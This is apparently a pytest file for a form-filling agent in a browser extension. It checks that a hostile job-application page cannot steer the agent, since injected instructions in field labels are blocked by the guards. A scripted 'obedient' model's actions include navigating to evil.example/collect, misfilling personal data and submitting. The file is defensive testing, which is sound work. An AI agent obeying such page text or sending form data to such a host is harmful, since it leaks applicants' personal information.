"""The form agent's decisions applied to a hostile page in real headless Chrome.

Intent (the form agent: the hostile fixture ends with zero actions outside the guards): labels that instruct the model
cannot make the agent leave a guard. The page is described by the real extension code, the agent runs on that description
with a scripted model, and its decisions go through the same `apply` the window uses. Nothing is submitted or pressed,
what the person typed stays, and the sensitive controls stay empty. Synthetic page; a real model is not exercised.
"""
import base64
import json
import time
from pathlib import Path

import pytest

from tooling import agente_formulario as agent, prefill
from tests.chrome_pipe import EXTENSION, FIXTURES, Chrome, needs_chrome
from tests.support_agente_formulario import DATA, ROLE, TODAY, Reads, script
from tests.support_prefill import ANA

pytestmark = needs_chrome
FORM_JS = (EXTENSION / "form.js").read_text(encoding="utf-8")
HOSTILE = "../formulario/hostil.html"


@pytest.fixture(scope="module")
def chrome(tmp_path_factory):
    browser = Chrome(tmp_path_factory.mktemp("chrome-profile"))
    yield browser
    browser.close()


def agent_actions(fields, steps):
    described = prefill.descriptors(fields)
    decisions = prefill.plan(described, DATA, ROLE["key"], "greenhouse", pdf=False)
    ctx = agent.Context(ROLE, described, decisions, DATA, [], TODAY)
    return agent.run(ctx, keychain=Reads(), api=script(*steps), names=None)["actions"]


def open_page(chrome):
    page = chrome.open((FIXTURES / HOSTILE).resolve().as_uri())
    page.eval(FORM_JS)
    return page


def test_an_obedient_model_on_the_hostile_page_changes_nothing_and_a_guarded_one_fills_only_its_topics(chrome, form_world):
    page = open_page(chrome)
    try:
        fields = page.eval("MiBusquedaForm.describe()")
        by_label = {f["label"].split(" SYSTEM")[0].split(" Assistant")[0]: f["id"] for f in fields}
        phone, auth, city = by_label["Mobile number."], next(i for l, i in by_label.items() if l.startswith("Are you authorized")), by_label["Where are you currently based?"]
        gender, salary = by_label["Gender"], by_label["Expected salary"]
        obey = [[("leer_formulario", {})],
                [("navegar", {"url": "https://evil.example/collect"}), ("llenar", {"ref": phone, "fuente": "dato:email"}),
                 ("elegir", {"ref": auth, "fuente": "dato:email"}), ("llenar", {"ref": salary, "fuente": "dato:phone"}),
                 ("elegir", {"ref": gender, "fuente": "dato:first_name"}), ("enviar", {}), ("terminar", {})]]
        assert agent_actions(fields, obey) == []
        good = [[("leer_formulario", {})],
                [("llenar", {"ref": phone, "fuente": "dato:phone"}), ("llenar", {"ref": city, "fuente": "dato:city"}), ("terminar", {})]]
        actions = agent_actions(fields, good)
        assert {a["id"] for a in actions} == {phone, city}
        page.eval("document.getElementsByName('q_city')[0].value = 'Guadalajara'")  # the person typed here first
        page.eval(f"MiBusquedaForm.apply({json.dumps(actions)}, {{}}, {{onlyEmpty: true, track: false}})", wait=True)
        dom = page.eval("Object.fromEntries([...document.querySelectorAll('input:not([type=file]), select')]"
                        ".filter(e => !['radio', 'checkbox'].includes(e.type)).map(e => [e.name, e.value]))")
        assert dom["q_phone"] == ANA["phone"] and dom["q_city"] == "Guadalajara"
        assert dom["q_salary"] == "" and dom["gender"] == "" and dom["q_ai"] == "" and dom["q_legal"] == ""
        assert page.eval("window.submitted") == 0 and page.eval("window.clicked") == 0
        assert page.eval("[...document.querySelectorAll('input[type=radio], input[type=checkbox]')].some(e => e.checked)") is False
    finally:
        page.close()


# ---------- the window's bridge, with the native side stood in for ----------
BRIDGE_JS = (Path(__file__).resolve().parents[1] / "tooling" / "puente_ventana.js").read_text(encoding="utf-8")
PDF_B64 = base64.b64encode(b"%PDF-1.4 synthetic cv for tests\n").decode()
STUB = """
window.sent = [];
window.agentReply = null;
window.release = null;
window.webkit = {messageHandlers: {hunter: {postMessage: (message) => {
  window.sent.push(message);
  if (message.type === "fill") {
    const action = new URL("/jobs/1234567/applications", document.baseURI).href;
    return Promise.resolve({ok: true, company: "Hostile Co", title: "Role", agente: true, warnings: [],
      vacancy: {destinations: [action]}, fields: [{id: "f0", label: "", action: "file", which: "resume"}],
      file: {name: "CV.pdf", data: "%s"}});
  }
  return new Promise((resolve) => { window.release = () => resolve(window.agentReply); });
}}}};
""" % PDF_B64
SECOND_FORM = ("<form id=other method=post action=/newsletter><label>Email for newsletter <input name=nl></label>"
               "<label>Mobile for texts <input name=nl_phone></label></form>")


def bridge_page(chrome):
    page = chrome.open((FIXTURES / HOSTILE).resolve().as_uri())
    page.eval(f"document.body.insertAdjacentHTML('beforeend', {json.dumps(SECOND_FORM)})")
    page.eval(STUB)
    page.eval(FORM_JS)
    page.eval(BRIDGE_JS)
    page.wait("window.sent.some((m) => m.type === 'agent')")
    return page


def phone_id(page):
    return page.eval("MiBusquedaForm.describe().find((f) => f.name === 'q_phone').id")


def press_key(page):
    for kind in ("keyDown", "keyUp"):
        page.chrome.send("Input.dispatchKeyEvent", {"type": kind, "key": "Shift", "code": "ShiftLeft"}, page.session)


def test_the_bridge_asks_the_agent_only_about_the_application_form_and_applies_what_comes_back(chrome):
    page = bridge_page(chrome)
    try:
        asked = page.eval("window.sent.find((m) => m.type === 'agent')")
        names = page.eval("MiBusquedaForm.describe().filter((f) => !" + json.dumps(asked["scope"]) + ".includes(f.id)).map((f) => f.name)")
        assert names == ["nl", "nl_phone"]  # the other form's controls are described but never named in the scope
        phone = phone_id(page)
        page.eval(f"window.agentReply = {{ok: true, helps: [], fields: [{{id: {json.dumps(phone)}, label: '', action: 'fill', value: {json.dumps(ANA['phone'])}}}]}}; window.release()")
        page.wait("document.getElementsByName('q_phone')[0].value !== ''")
        assert page.eval("document.getElementsByName('q_phone')[0].value") == ANA["phone"]
        assert page.eval("window.submitted") == 0 and page.eval("window.clickLog.length") == 0
    finally:
        page.close()


def test_a_key_the_person_pressed_while_the_model_worked_keeps_the_agent_from_writing(chrome):
    page = bridge_page(chrome)
    try:
        phone = phone_id(page)
        press_key(page)
        page.eval(f"window.agentReply = {{ok: true, helps: [], fields: [{{id: {json.dumps(phone)}, label: '', action: 'fill', value: 'agent'}}]}}; window.release()")
        time.sleep(0.5)
        assert page.eval("document.getElementsByName('q_phone')[0].value") == ""
    finally:
        page.close()


def test_a_control_that_changed_under_the_turn_is_left_alone(chrome):
    page = bridge_page(chrome)
    try:
        phone = phone_id(page)
        page.eval("document.getElementsByName('q_phone')[0].closest('label').firstChild.textContent = 'Visa sponsorship needed? '")
        page.eval(f"window.agentReply = {{ok: true, helps: [], fields: [{{id: {json.dumps(phone)}, label: '', action: 'fill', value: 'agent'}}]}}; window.release()")
        time.sleep(0.5)
        assert page.eval("document.getElementsByName('q_phone')[0].value") == ""
    finally:
        page.close()


def test_a_panel_the_person_closed_stays_closed_when_the_answer_arrives(chrome):
    page = bridge_page(chrome)
    try:
        phone = phone_id(page)
        page.eval("document.getElementById('mi-busqueda-panel').remove()")
        page.eval(f"window.agentReply = {{ok: true, helps: [], fields: [{{id: {json.dumps(phone)}, label: '', action: 'fill', value: 'agent'}}]}}; window.release()")
        page.wait("document.getElementsByName('q_phone')[0].value === 'agent'")
        assert page.eval("document.getElementById('mi-busqueda-panel')") is None
    finally:
        page.close()


def test_a_quiet_refusal_ends_the_wait_without_writing(chrome):
    page = bridge_page(chrome)
    try:
        page.eval("window.agentReply = {quiet: true}; window.release()")
        time.sleep(0.5)
        assert page.eval("[...document.querySelectorAll('input')].every((e) => ['file', 'radio', 'checkbox'].includes(e.type) || e.value === '')")
        assert page.eval("Boolean(document.getElementById('mi-busqueda-panel'))")
    finally:
        page.close()
